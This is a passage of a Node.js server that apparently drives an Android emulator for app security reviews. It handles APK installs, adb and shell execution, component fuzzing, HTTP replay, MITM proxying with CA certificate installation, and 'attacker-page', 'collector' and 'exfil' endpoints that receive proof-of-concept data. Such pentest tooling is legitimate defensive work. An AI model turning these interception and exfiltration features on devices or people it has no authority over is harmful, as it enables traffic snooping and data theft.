  const normalized = normalizeManualCommand(command);
  const streaming = /\b(?:logcat|top|tail\s+-f|watch)\b/i.test(normalized);
  const timeoutMs = streaming ? 20000 : EXEC_TIMEOUT_MS;
  const result = await run(["sh", "-c", normalized], {
    timeoutMs,
    maxOutput: 30000,
    env,
  });
  if (result.timedOut) {
    result.stderr = `${result.stderr || ""}\n[stopped after ${Math.round(timeoutMs / 1000)}s; partial output]`.trim();
  }
  return result;
}

async function detectTools() {
  if (toolsCache.tools && Date.now() - toolsCache.at < 60000) return toolsCache.tools;
  const definitions = [
    ["adb", "adb version"],
    ["frida", "frida --version"],
    ["frida-ps", "frida-ps --version"],
    ["objection", "objection --version"],
    ["mitmdump", "mitmdump --version"],
    ["apktool", "apktool --version"],
    ["jadx", "jadx --version"],
    ["keytool", "keytool -help"],
    ["apksigner", "apksigner --version"],
    ["aapt", "aapt version"],
    ["aapt2", "aapt2 version"],
    ["python3", "python3 --version"],
    ["curl", "curl --version"],
    ["unzip", "unzip -v"],
  ];
  const tools = [];
  for (const [name, command] of definitions) {
    const result = await run(["sh", "-c", command], { timeoutMs: 15000, maxOutput: 4000 }).catch(() => null);
    const output = `${result?.stdout || ""}\n${result?.stderr || ""}`.trim().split(/\r?\n/).filter(Boolean)[0] || "";
    tools.push({ name, available: Boolean(result && result.code === 0), version: output.slice(0, 160) });
  }
  toolsCache = { at: Date.now(), tools };
  return tools;
}

async function stopFrida() {
  await adb(["shell", "killall", "frida-server"], { timeoutMs: 15000 }).catch(() => null);
  state.fridaReady = false;
  state.fridaServer = null;
  state.fridaReason = "Frida server is stopped.";
}

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, "http://127.0.0.1");
  res.setHeader("Content-Type", "application/json");
  if (url.pathname === "/health") {
    res.statusCode = 200;
    res.end(JSON.stringify(deviceHealth()));
    return;
  }
  const attackerPageMatch = url.pathname.match(/^\/attacker-page\/([a-f0-9]{16,64})\/([A-Za-z0-9_-]+)$/i);
  if (attackerPageMatch && req.method === "GET") {
    res.statusCode = 200;
    res.setHeader("Content-Type", "text/html; charset=utf-8");
    res.setHeader("Cache-Control", "no-store, max-age=0");
    res.end(attackerPageHtml(attackerPageMatch[1].toLowerCase(), attackerPageMatch[2]));
    return;
  }
  const collectorMatch = url.pathname.match(/^\/collector\/([a-f0-9]{16,64})$/i);
  if (collectorMatch && req.method === "POST") {
    const chunks = [];
    let size = 0;
    req.on("data", (chunk) => {
      size += chunk.length;
      if (size > 1024 * 1024) { req.destroy(); return; }
      chunks.push(chunk);
    });
    req.on("end", () => {
      try {
        const raw = Buffer.concat(chunks).toString("utf8");
        let body = null;
        try { body = JSON.parse(raw); } catch { body = null; }
        const token = collectorMatch[1].toLowerCase();
        attackerCollectorStore.set(token, {
          received_at: new Date().toISOString(),
          body,
          raw: raw.slice(0, 200000),
        });
        res.statusCode = 200;
        res.end(JSON.stringify({ ok: true, received: true }));
      } catch (error) {
        res.statusCode = 400;
        res.end(JSON.stringify({ error: publicError(error) }));
      }
    });
    req.on("error", () => {
      try { res.statusCode = 400; res.end(JSON.stringify({ error: "Could not read collector body." })); } catch {}
    });
    return;
  }
  const exfilMatch = url.pathname.match(/^\/exfil\/([a-f0-9]{16,64})$/i);
  if (exfilMatch && req.method === "POST") {
    let body;
    try {
      body = await readBody(req);
    } catch (error) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: publicError(error) }));
      return;
    }
    const token = exfilMatch[1].toLowerCase();
    helperExfilStore.set(token, { received_at: new Date().toISOString(), body });
    res.statusCode = 200;
    res.end(JSON.stringify({ ok: true, received: true }));
    return;
  }
  if (!authorized(req)) {
    res.statusCode = 401;
    res.end(JSON.stringify({ error: "Unauthorized." }));
    return;
  }
  if (url.pathname === "/attacker/host" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    res.statusCode = 200;
    res.end(JSON.stringify({ ok: true, ...handleAttackerHost(body) }));
    return;
  }
  const attackerResultMatch = url.pathname.match(/^\/attacker\/result\/([a-f0-9]{16,64})$/i);
  if (attackerResultMatch && req.method === "GET") {
    const token = attackerResultMatch[1].toLowerCase();
    const record = attackerCollectorStore.get(token) || null;
    res.statusCode = 200;
    res.end(JSON.stringify({ received: Boolean(record), ...(record || {}) }));
    return;
  }
  if (url.pathname === "/devices" && req.method === "GET") {
    try {
      res.statusCode = 200;
      res.end(JSON.stringify(await listExternalDevices()));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    }
    return;
  }
  if (url.pathname === "/external/config" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    externalRuntime = {
      server: String(body.adb_server || "").trim(),
      serial: String(body.serial || "").trim(),
      address: String(body.adb_address || "").trim(),
    };
    externalDevicesCache = { at: 0, promise: null, value: null };
    try {
      res.statusCode = 200;
      res.end(JSON.stringify({ ok: true, external_configured: externalConfigured(), adb_server: externalRuntime.server || null, selected_serial: externalRuntime.serial || null }));
    } catch (error) {
      res.statusCode = 500;
      res.end(JSON.stringify({ error: publicError(error) }));
    }
    return;
  }
  if (url.pathname === "/logs" && req.method === "GET") {
    const since = Number(url.searchParams.get("since") || 0);
    const lines = LOG_RING.filter((line) => line.seq > since).slice(-200);
    res.statusCode = 200;
    res.end(JSON.stringify({ lines, next: lines.length ? lines[lines.length - 1].seq : since }));
    return;
  }
  if (url.pathname === "/device/release" && req.method === "POST") {
    if (state.idleTimer) {
      clearTimeout(state.idleTimer);
      state.idleTimer = null;
    }
    state.deviceReviewId = null;
    res.statusCode = 200;
    res.end(JSON.stringify(deviceHealth()));
    return;
  }
  if (url.pathname === "/device/start" && req.method === "POST") {
    clearStaleSuite();
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "").trim();
    // A reused warm slot can keep running while its Android system server
    // has crashed. Every probe then fails with "app not running". Detect the
    // dead activity service and reboot the guest before leasing it.
    if (state.ready && !state.booting) {
      const activityService = await adb(["shell", "service", "check", "activity"], { timeoutMs: 10000 }).catch(() => null);
      if (!/found/i.test(String(activityService?.stdout || ""))) {
        state.ready = false;
        state.detail = "Android system server is unhealthy; rebooting the guest.";
        state.booting = (async () => {
          await adb(["shell", "reboot"], { timeoutMs: 15000 }).catch(() => null);
          for (let attempt = 0; attempt < 80; attempt += 1) {
            const completed = await adb(["shell", "getprop", "sys.boot_completed"], { timeoutMs: 15000 }).catch(() => null);
            if (String(completed?.stdout || "").trim() === "1") break;
            await sleep(3000);
          }
          await enableEmulatorNetwork().catch(() => null);
          startEmulatorAdbProxy();
          state.ready = true;
          state.detail = `Emulator API ${state.apiLevel || API_LEVEL} is ready after a guest reboot.`;
          log("guest rebooted after system-server failure");
        })().finally(() => { state.booting = null; });
      }
    }
    const lease = body.lease !== false;
    state.manualStop = false;
    if (state.ready || state.booting) state.startRequestedAt = 0;
    else if (!state.startRequestedAt) state.startRequestedAt = Date.now();
    if (lease && !reviewId) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "review_id is required to lease the device." }));
      return;
    }
    if (lease && state.ready && state.deviceReviewId && reviewId !== state.deviceReviewId) {
      // A completed or cancelled review can leave a stale lease. Do not block a
      // new scan unless a suite is actually running on the device.
      if (state.suiteActive || Number(state.activeRuns) > 0) {
        res.statusCode = 409;
        res.end(JSON.stringify({ error: "The device is leased to another review. Try again when it is idle." }));
        return;
      }
      log("replacing stale device lease", state.deviceReviewId, "->", reviewId);
    }
    if (lease) state.deviceReviewId = reviewId;
    // Do not queue another boot for every 15s poll while the first boot is
    // already in progress. That produced duplicate emulator starts and
    // repeated 946 MB snapshot copies on this host.
    if (!state.ready && state.booting) {
      res.statusCode = 202;
      res.end(JSON.stringify(deviceHealth()));
      return;
    }
    const requestedMode = normalizeDeviceMode(body.mode || state.mode || DEFAULT_DEVICE_MODE);
    if (!state.ready || state.mode !== requestedMode) {
      ensureEmulator({ mode: requestedMode }).catch((error) => {
        state.detail = String(error?.message || error);
      });
      scheduleIdleStop();
    }
    res.statusCode = state.ready && state.mode === requestedMode ? 200 : 202;
    res.end(JSON.stringify(deviceHealth()));
    return;
  }
  if (url.pathname === "/device/install" && req.method === "POST") {
    let body;
    try { body = await readBody(req); } catch (error) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: publicError(error) }));
      return;
    }
    const reviewId = String(body.review_id || "").trim();
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const apkRelative = String(body.apk_path || "");
    const apkFile = path.resolve(DATA_DIR, apkRelative);
    if (!apkFile.startsWith(`${DATA_DIR}${path.sep}`) || !fs.existsSync(apkFile)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "The uploaded package is not available." }));
      return;
    }
    beginRun();
    try {
      // An explicit upload always installs, including on external devices.
      // Only review scans that opt into use_installed_app skip the install.
      const installed = await enqueueDeviceOperation(async () => {
        const result = await installPackage(apkFile, String(body.filename || path.basename(apkFile)), body.package_name || null, { useInstalled: false, installExternal: true });
        if (result?.packageName) {
          await launchApp(result.packageName, String(body.launcher_activity || "")).catch(() => null);
        }
        return result;
      });
      res.statusCode = 200;
      res.end(JSON.stringify({ ok: !installed?.skipped && !installed?.error, ...installed }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/uninstall" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const packageName = String(body.package || "").trim();
    if (!/^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+$/.test(packageName)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A valid package name is required." }));
      return;
    }
    beginRun();
    try {
      const result = await adb(["uninstall", packageName], { timeoutMs: 120000, maxOutput: 10000 });
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: result.code === 0,
        package: packageName,
        stdout: truncate(result.stdout, 4000),
        stderr: truncate(result.stderr, 4000),
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/clean" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const keep = String(body.keep || "").trim();
    beginRun();
    try {
      const listed = await adb(["shell", "pm", "list", "packages", "-3"], { timeoutMs: 30000, maxOutput: 20000 });
      const packages = String(listed.stdout || "")
        .split(/\r?\n/)
        .map((line) => line.replace(/^package:/, "").trim())
        .filter((name) => /^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+$/.test(name))
        .filter((name) => name !== keep);
      const removed = [];
      const failed = [];
      for (const packageName of packages) {
        const result = await adb(["uninstall", packageName], { timeoutMs: 60000, maxOutput: 4000 });
        if (result.code === 0) removed.push(packageName);
        else failed.push({ package: packageName, error: String(result.stderr || result.stdout || "uninstall failed").slice(0, 300) });
      }
      res.statusCode = 200;
      res.end(JSON.stringify({ ok: failed.length === 0, kept: keep || null, removed, failed }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/components" && req.method === "GET") {
    const reviewId = url.searchParams.get("review_id") || "";
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const packageName = String(url.searchParams.get("package") || "").trim();
    if (!/^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+$/.test(packageName)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A valid package name is required." }));
      return;
    }
    beginRun();
    try {
      const components = await listPackageComponents(packageName);
      res.statusCode = 200;
      res.end(JSON.stringify({ package: packageName, components }));
    } catch (error) {
      res.statusCode = Number(error?.status) || 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/component" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const packageName = String(body.package || "").trim();
    const kind = String(body.kind || "activity").toLowerCase();
    const name = String(body.name || "").trim();
    if (!/^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+$/.test(packageName)
      || !/^[A-Za-z0-9_.$]+$/.test(name)
      || !["activity", "service", "receiver", "provider"].includes(kind)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A valid package, kind, and component name are required." }));
      return;
    }
    beginRun();
    try {
      const result = await launchComponent(packageName, kind, name, body.authorities || null);
      const failed = /Permission Denial|SecurityException|Error:/i.test(`${result.stdout || ""}\n${result.stderr || ""}`);
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: result.code === 0 && !failed,
        kind,
        name,
        exit_code: result.code,
        stdout: truncate(result.stdout, 6000),
        stderr: truncate(result.stderr, 6000),
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/fuzz-components" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const packageName = String(body.package || "").trim();
    const kind = String(body.kind || "activity").toLowerCase();
    if (!/^[A-Za-z][A-Za-z0-9_]*(\.[A-Za-z][A-Za-z0-9_]*)+$/.test(packageName)
      || !["activity", "service", "receiver", "provider"].includes(kind)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A valid package and component kind are required." }));
      return;
    }
    beginRun();
    try {
      const components = await listPackageComponents(packageName);
      const key = kind === "activity" ? "activities" : kind === "service" ? "services" : kind === "receiver" ? "receivers" : "providers";
      const all = components[key] || [];
      const exported = all.filter((component) => component.exported);
      const targets = (exported.length ? exported : all).slice(0, Math.min(20, Math.max(1, Number(body.limit) || 20)));
      const results = [];
      for (const component of targets) {
        const result = await launchComponent(packageName, kind, component.name, component.authorities, 12000);
        const failed = /Permission Denial|SecurityException|Error:/i.test(`${result.stdout || ""}\n${result.stderr || ""}`);
        results.push({
          name: component.name,
          exported: component.exported,
          permission: component.permission,
          ok: result.code === 0 && !failed,
          exit_code: result.code,
          stdout: truncate(result.stdout, 1500),
          stderr: truncate(result.stderr, 1500),
        });
        await sleep(400);
      }
      res.statusCode = 200;
      res.end(JSON.stringify({ package: packageName, kind, results }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/adb" && req.method === "POST") {
    let body;
    try { body = await readBody(req); } catch (error) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: publicError(error) }));
      return;
    }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const argv = parseConsoleArgv(body.command);
    if (!argv.length) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "Enter an adb command." }));
      return;
    }
    const manual = body.manual === true;
    if (manual) {
      if (!MANUAL_ADB_COMMANDS.has(argv[0])) {
        res.statusCode = 400;
        res.end(JSON.stringify({ error: `Manual mode accepts adb ${[...MANUAL_ADB_COMMANDS].join(", ")}.` }));
        return;
      }
    } else {
      if (!CONSOLE_COMMANDS.has(argv[0])) {
        res.statusCode = 400;
        res.end(JSON.stringify({ error: `Command must start with one of: ${[...CONSOLE_COMMANDS].join(", ")}.` }));
        return;
      }
      const validationError = validateCommands([{ argv }]);
      if (validationError) {
        res.statusCode = 400;
        res.end(JSON.stringify({ error: validationError }));
        return;
      }
    }
    beginRun();
    try {
      const result = await adb(argv, { timeoutMs: 60000, maxOutput: 30000 });
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: result.code === 0,
        argv,
        exit_code: result.code,
        stdout: truncate(result.stdout, 20000),
        stderr: truncate(result.stderr, 8000),
        duration_ms: result.duration_ms,
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/exec" && req.method === "POST") {
    let body;
    try { body = await readBody(req); } catch (error) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: publicError(error) }));
      return;
    }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const command = String(body.command || "").trim();
    if (!command || command.length > 20000) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "Enter a command under 20000 characters." }));
      return;
    }
    const execError = sharedExecError(command);
    if (execError) {
      res.statusCode = 403;
      res.end(JSON.stringify({ error: execError }));
      return;
    }
    beginRun();
    try {
      const result = await runManualCommand(command);
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: result.code === 0,
        command,
        exit_code: result.code,
        stdout: truncate(result.stdout, 20000),
        stderr: truncate(result.stderr, 8000),
        duration_ms: result.duration_ms,
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/pull" && req.method === "POST") {
    let body;
    try { body = await readBody(req); } catch (error) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: publicError(error) }));
      return;
    }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const devicePath = String(body.path || "").trim();
    if (!devicePath || !devicePath.startsWith("/") || devicePath.length > 1000) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "Enter an absolute device path." }));
      return;
    }
    const safeId = String(reviewId || "shared").replace(/[^A-Za-z0-9._-]/g, "_").slice(0, 80) || "shared";
    const destination = path.join("/data/pulls", safeId);
    fs.mkdirSync(destination, { recursive: true });
    beginRun();
    try {
      const pulled = await adb(["pull", devicePath, destination], { timeoutMs: 180000, maxOutput: 20000 });
      if (pulled.code !== 0) {
        res.statusCode = 502;
        res.end(JSON.stringify({ error: String(pulled.stderr || pulled.stdout || "adb pull failed.").slice(0, 500) }));
        return;
      }
      const base = path.basename(devicePath) || `pull-${Date.now()}`;
      let local = path.join(destination, base);
      if (!fs.existsSync(local)) {
        const entries = fs.readdirSync(destination).filter((name) => name.startsWith(base));
        if (entries.length) local = path.join(destination, entries[0]);
      }
      if (!fs.existsSync(local)) {
        res.statusCode = 502;
        res.end(JSON.stringify({ error: "adb pull did not create a local file." }));
        return;
      }
      let filename = path.basename(local);
      if (fs.statSync(local).isDirectory()) {
        const zipName = `${filename}.zip`;
        const zipPath = path.join(destination, zipName);
        const zipped = await run(["zip", "-r", zipPath, filename], { cwd: destination, timeoutMs: 120000, maxOutput: 4000 });
        if (zipped.code !== 0) {
          res.statusCode = 502;
          res.end(JSON.stringify({ error: String(zipped.stderr || "Could not archive the pulled directory.").slice(0, 500) }));
          return;
        }
        local = zipPath;
        filename = zipName;
      }
      let preview = null;
      try {
        const stat = fs.statSync(local);
        if (stat.isFile() && stat.size <= 128 * 1024) {
          const buffer = fs.readFileSync(local);
          if (!buffer.includes(0)) {
            preview = {
              text: buffer.toString("utf8").slice(0, 64000),
              size_bytes: stat.size,
              truncated: stat.size > 64000,
            };
          }
        }
      } catch { /* preview is optional */ }
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: true,
        local_path: path.relative("/data", local).split(path.sep).join("/"),
        filename,
        preview,
        stdout: truncate(pulled.stdout, 4000),
        stderr: truncate(pulled.stderr, 4000),
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/replay" && req.method === "POST") {
    let body = {};
    try {
      body = await readBody(req);
    } catch (error) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: publicError(error) }));
      return;
    }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    const method = String(body.method || "GET").toUpperCase();
    if (!["GET", "HEAD", "OPTIONS"].includes(method) && body.allow_state_changing !== true) {
      res.statusCode = 403;
      res.end(JSON.stringify({ error: "State-changing replay requires allow_state_changing." }));
      return;
    }
    let target;
    try {
      target = new URL(String(body.url || ""));
    } catch {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A valid HTTP or HTTPS URL is required." }));
      return;
    }
    if (!["http:", "https:"].includes(target.protocol)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "Only HTTP and HTTPS replay is supported." }));
      return;
    }
    if (replayHostBlocked(target.hostname)) {
      res.statusCode = 403;
      res.end(JSON.stringify({ error: "Replay to this host is blocked." }));
      return;
    }
    const headers = {};
    for (const [key, value] of Object.entries(body.headers && typeof body.headers === "object" ? body.headers : {})) {
      if (!/^[A-Za-z0-9-]+$/.test(key)) continue;
      if (/^(host|content-length|connection|transfer-encoding|accept-encoding)$/i.test(key)) continue;
      headers[key] = String(value).slice(0, 4000);
    }
    const controller = new AbortController();
    // Fixed replay budget. The caller does not get to choose a timer duration.
    const timeoutMs = 20000;
    const timer = setTimeout(() => controller.abort(), timeoutMs);
    const started = Date.now();
    try {
      const response = await fetch(target, {
        method,
        headers,
        body: ["GET", "HEAD"].includes(method) ? undefined : (body.body ? String(body.body).slice(0, 200000) : undefined),
        redirect: "manual",
        signal: controller.signal,
      });
      const responseBody = await readResponseText(response, 1024 * 1024);
      const responseHeaders = {};
      for (const [key, value] of response.headers.entries()) {
        if (/^set-cookie$/i.test(key)) continue;
        responseHeaders[key] = value;
      }
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: true,
        status: response.status,
        status_text: response.statusText,
        url: response.url,
        headers: responseHeaders,
        body_excerpt: truncate(responseBody.text, 4000),
        body_bytes: responseBody.bytes,
        body_truncated: responseBody.truncated,
        duration_ms: Date.now() - started,
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error), duration_ms: Date.now() - started }));
    } finally {
      clearTimeout(timer);
    }
    return;
  }
  if (url.pathname === "/device/ws" && req.method === "POST") {
    let body = {};
    try {
      body = await readBody(req);
    } catch (error) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: publicError(error) }));
      return;
    }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    let target;
    try {
      target = new URL(String(body.url || ""));
    } catch {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "A valid ws:// or wss:// URL is required." }));
      return;
    }
    if (!["ws:", "wss:"].includes(target.protocol)) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "Only ws:// and wss:// URLs are supported." }));
      return;
    }
    const origin = String(body.origin || "https://example.invalid");
    const httpUrl = `${target.protocol === "wss:" ? "https" : "http"}://${target.host}${target.pathname}${target.search}`;
    const result = await run([
      "curl", "-sS", "-i", "-N", "--max-time", "10",
      "-H", "Connection: Upgrade",
      "-H", "Upgrade: websocket",
      "-H", "Sec-WebSocket-Version: 13",
      "-H", "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==",
      "-H", `Origin: ${origin}`,
      httpUrl,
    ], { timeoutMs: 15000, maxOutput: 20000 });
    const output = `${result.stdout || ""}\n${result.stderr || ""}`;
    const status = Number(/HTTP\/\d(?:\.\d)?\s+(\d{3})/.exec(output)?.[1] || 0) || null;
    res.statusCode = 200;
    res.end(JSON.stringify({
      ok: true,
      status,
      accepted: status === 101,
      origin,
      excerpt: truncate(output, 2000),
    }));
    return;
  }
  if (url.pathname === "/device/tools" && req.method === "GET") {
    try {
      res.statusCode = 200;
      res.end(JSON.stringify({ tools: await detectTools() }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    }
    return;
  }
  if (url.pathname === "/device/proxy" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const action = String(body.action || "start");
    const requestedProxy = String(body.proxy || "").trim();
    beginRun();
    try {
      if (action === "set") {
        if (!/^[A-Za-z0-9_.-]+:\d{1,5}$/.test(requestedProxy)) {
          res.statusCode = 400;
          res.end(JSON.stringify({ error: "Enter a proxy as host:port." }));
          return;
        }
        await adb(["shell", "settings", "put", "global", "http_proxy", requestedProxy], { timeoutMs: 15000 });
        state.proxy = requestedProxy;
        res.statusCode = 200;
        res.end(JSON.stringify({ ok: true, proxy: requestedProxy, mitm_running: Boolean(state.mitm) }));
        return;
      }
      if (action === "stop") {
        await stopMitm();
        state.proxy = null;
        res.statusCode = 200;
        res.end(JSON.stringify({ ok: true, proxy: null, mitm_running: false }));
        return;
      }
      await startMitm();
      const caInstalled = await installMitmCa();
      await setProxy(MITM_PORT);
      state.proxy = `${MITM_HOST}:${MITM_PORT}`;
      res.statusCode = 200;
      res.end(JSON.stringify({
        ok: true,
        proxy: state.proxy,
        port: MITM_PORT,
        mitm_running: Boolean(state.mitm),
        ca_installed: caInstalled,
      }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/ca" && req.method === "POST") {
    let body = {};
    try { body = await readBody(req); } catch { body = {}; }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    beginRun();
    try {
      await startMitm();
      const installed = await installMitmCa();
      res.statusCode = 200;
      res.end(JSON.stringify({ ok: installed, installed }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/ca/upload" && req.method === "POST") {
    let body = {};
    try {
      body = await readBody(req);
    } catch (error) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: publicError(error) }));
      return;
    }
    const reviewId = String(body.review_id || "");
    if (!deviceReviewMatches(reviewId)) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: deviceLeaseError() }));
      return;
    }
    if (!state.ready) {
      res.statusCode = 409;
      res.end(JSON.stringify({ error: "The device is not running." }));
      return;
    }
    const filename = (String(body.filename || "uploaded-ca.pem").replace(/[^A-Za-z0-9._-]/g, "_").slice(0, 80)) || "uploaded-ca.pem";
    let buffer = null;
    if (typeof body.pem === "string" && body.pem.includes("BEGIN CERTIFICATE")) {
      buffer = Buffer.from(body.pem, "utf8");
    } else if (typeof body.data === "string" && body.data.trim()) {
      buffer = Buffer.from(body.data.replace(/\s+/g, ""), "base64");
    }
    if (!buffer || !buffer.length) {
      res.statusCode = 400;
      res.end(JSON.stringify({ error: "Provide the certificate as PEM text or base64 data." }));
      return;
    }
    if (buffer.length > 256 * 1024) {
      res.statusCode = 413;
      res.end(JSON.stringify({ error: "The certificate file is too large." }));
      return;
    }
    beginRun();
    try {
      fs.mkdirSync(CUSTOM_CA_DIR, { recursive: true });
      const caPath = path.join(CUSTOM_CA_DIR, filename);
      fs.writeFileSync(caPath, buffer);
      const result = await installCaFile(caPath, filename);
      res.statusCode = 200;
      res.end(JSON.stringify({ ok: Boolean(result.installed), filename, ...result }));
    } catch (error) {
      res.statusCode = 502;
      res.end(JSON.stringify({ error: publicError(error) }));
    } finally {
      endRun();
    }
    return;
  }
  if (url.pathname === "/device/unpin" && req.method === "POST") {
